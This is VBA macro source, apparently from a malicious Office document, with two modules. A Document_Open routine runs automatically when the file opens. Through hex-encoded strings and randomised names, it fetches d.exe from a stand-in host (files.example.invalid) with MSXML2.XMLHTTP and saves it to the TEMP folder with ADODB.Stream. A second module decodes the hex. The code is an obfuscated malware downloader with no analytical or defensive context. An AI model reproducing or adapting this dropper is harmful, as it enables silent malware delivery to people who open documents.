Attribute VB_Name = "Module1"
Sub Document_Open()
Dim shsuqxrpkxrhydgsu, ozfeqgk
Set shsuqxrpkxrhydgsu = CreateObject(gqihogetrzgyfag("4d53584d4c") & gqihogetrzgyfag("322e584d4c48545450"))
shsuqxrpkxrhydgsu.Open gqihogetrzgyfag("474554"), gqihogetrzgyfag("6874") & gqihogetrzgyfag("74703a2f2f66696c65732e6578616d706c652e696e76616c69642f642e657865"), False
shsuqxrpkxrhydgsu.Send
Set ozfeqgk = CreateObject(gqihogetrzgyfag("41444f44422e5374") & gqihogetrzgyfag("7265616d"))
ozfeqgk.Type = 1
ozfeqgk.Open
ozfeqgk.Write shsuqxrpkxrhydgsu.ResponseBody
ozfeqgk.SaveToFile Environ("TEMP") & "\d.exe", 2
End Sub

Attribute VB_Name = "Module2"
Function gqihogetrzgyfag(ByVal ljdfjrlgt As String) As String
Dim bdbbsenjyr As Long
For bdbbsenjyr = 1 To Len(ljdfjrlgt) Step 2
gqihogetrzgyfag = gqihogetrzgyfag & Chr$(Val("&H" & Mid$(ljdfjrlgt, bdbbsenjyr, 2)))
Next bdbbsenjyr
End Function
